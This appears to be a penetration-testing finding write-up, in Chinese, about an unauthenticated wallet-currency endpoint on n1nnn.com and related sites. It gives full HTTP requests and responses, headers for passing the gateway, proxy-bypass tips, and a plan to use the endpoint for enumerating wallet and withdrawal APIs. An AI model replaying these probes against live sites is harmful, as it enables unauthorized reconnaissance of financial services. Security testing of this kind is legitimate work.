# n1nnn.com /api/wallet/wallet_list 零凭据读取钱包币种字典

## 前置条件
- 目标为同族 H5 站点网关，请求需带完整 H5 头族：`version` / `client-type` / `tenant` / `langue`
- **零账号、零 Cookie、零 Authorization**
- 直连出口（`curl --noproxy '*'`；requests 用 `session.trust_env = False`），避免代理改写

## 三发定性（缺一不可）

### 1) 方法对照：GET 同路径 → 405 + traceId
证明该路径在网关白名单内、存在真实 handler，只是方法不被支持。

```http
GET /api/wallet/wallet_list HTTP/1.1
Host: <target>
version: 3.1.5
client-type: h5
tenant: <tenant>
langue: en
```

→ `HTTP 405 / 135B`

```json
{"code":405,"traceId":"<hex>","message":"The current request method is not supported[28030955]","data":null,"succeed":false}
```

### 2) 命中：POST 空体 → code:0 + 业务数据（零凭据）
```http
POST /api/wallet/wallet_list HTTP/1.1
Host: <target>
version: 3.1.5
client-type: h5
tenant: <tenant>
langue: en
Content-Length: 0
```

→ `HTTP 200 / 99B`

```json
{"code":0,"traceId":null,"message":"Success","data":[{"code":"USDT","name":"USDT"}],"succeed":true}
```

### 3) 阴性对照：随机路径
```http
GET /api/zzq_notexist_abc HTTP/1.1
（同头族）
```
→ `HTTP 200 / 106B`

```json
{"code":401,"message":"The request is unauthorized or the login credentials have expired","succeed":false}
```

## 判据
| 观察 | 结论 |
|---|---|
| GET 同路径回 405 + traceId，随机路径回 200/106B code:401 | 405 不是全站兜底，是白名单内真实 handler 的方法校验 |
| POST 空体回 code:0 + data 数组 | 零凭据被业务层受理 |
| 随机路径也回 200 + 同结构 data | 网关统一伪造，本结论作废 |

## 影响边界（如实声明）
- 泄露内容仅为公开币种字典（`code`/`name`），**无账户、无个人数据、无金额**，定 low。
- 真实价值：确认 `/api/wallet/*` 前缀存在未鉴权 handler，可作为后续钱包/提现接口枚举的锚点（同族站点常在同前缀下挂更多 action）。

## 失败时的常见原因
1. 缺 H5 头族（`version`/`client-type`/`tenant`/`langue`）→ 落参数错误或租户错误档，看不到 code:0。
2. `tenant` 与站点不匹配 → 返回别的站点配置或 401。
3. 只发 GET 就判"接口不存在" → 必须用 POST 复测（405 是正向信号，不是阴性）。
4. 走本机 HTTP 代理 → 响应被改写/拦截，加 `--noproxy '*'`。

## 证伪条件
GET 与 POST 都回落统一 401 档，或 POST 返回 401/参数错误而非 code:0 → 该路径未被零凭据受理。